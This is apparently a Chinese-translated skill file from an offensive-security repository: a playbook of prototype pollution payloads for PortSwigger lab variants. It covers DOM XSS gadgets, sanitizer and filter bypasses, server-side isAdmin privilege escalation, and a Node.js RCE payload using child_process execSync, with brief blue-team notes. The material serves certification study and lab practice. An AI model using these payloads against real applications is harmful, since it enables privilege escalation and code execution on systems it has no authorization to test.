---
name: Prototype Pollution — Complete Deep Dive
title: 原型链污染 — 完整深度剖析
description: 完整的 PortSwigger 深度剖析，针对每一种实验环境变体给出精确 Payload，包含零日技术。
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/prototype-pollution/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# 原型链污染 — 完整深度剖析

> **深度剖析实验手册** — 覆盖每一种 PortSwigger 实验环境变体，给出精确 Payload、
> 绕过技术与零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实漏洞赏金狩猎
- 构建漏洞利用链
- 理解绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准实验环境 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞组合。

## 实验手册

### 实验 1：通过浏览器 API 的客户端污染 🟡 从业者
```
?__proto__[testproperty]=testvalue
```
检查：在控制台中查看 `Object.prototype.testproperty` → 若为 `testvalue`，则已被污染。
---

### 实验 2：通过客户端原型链污染实现 DOM XSS 🟡 从业者
找到一个 gadget（被用于 sink 的属性）：
```
?__proto__[transport_url]=data:,alert(1)//
```
---

### 实验 3：替代的原型链污染向量 🟡 从业者
```
?__proto__[sequence]=alert(1)-
```
或者：用 `constructor.prototype` 替代 `__proto__`。
---

### 实验 4：绕过有缺陷的净化 🟡 从业者
若净化器会剥离 `__proto__`，可尝试 `con].__pro__]` 模式。尝试 `constructor[prototype]` 或嵌套的 `__pro__proto__to__`。
---

### 实验 5：第三方库原型链污染 🟡 从业者
针对特定库的 gadget。使用 DOM Invader（Burp）自动检测可污染的属性与 gadget。
---

### 实验 6：服务端权限提升 🟡 从业者
```json
{"__proto__":{"isAdmin":true}}
```
污染 `Object.prototype` → 所有对象都继承 `isAdmin: true`。
---

### 实验 7：无回显检测 🟡 从业者
```json
{"__proto__":{"status":555}}
```
如果响应码变为 555 → 确认存在服务端污染。
---

### 实验 8：绕过有缺陷的输入过滤器 🟡 从业者
```json
{"constructor":{"prototype":{"isAdmin":true}}}
```
或者：`{"__proto__":{"json spaces":10}}` → 响应格式发生变化 = 已确认。
---

### 实验 9：服务端 RCE 🔴 专家
```json
{"__proto__":{"shell":"node","NODE_OPTIONS":"--require /proc/self/environ"}}
```
或通过 child_process gadget：`{"__proto__":{"execArgv":["--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"]}}}`
---

### 实验 10：窃取敏感数据 🔴 专家
```json
{"__proto__":{"content-type":"application/json","json spaces":10}}
```
然后找出在反射响应中泄露数据的属性。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建用于屏蔽通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失败时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 上搜索新的绕过方法
4. 与其他漏洞组合以升级影响
5. 尝试编码变体：URL、双重 URL、Unicode、十六进制


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对各类漏洞的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基于简单字符串匹配的 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技术：[绕过方式说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 净化并严格对所有输入进行类型检查。
- **最小权限：** 限制组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/prototype-pollution/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
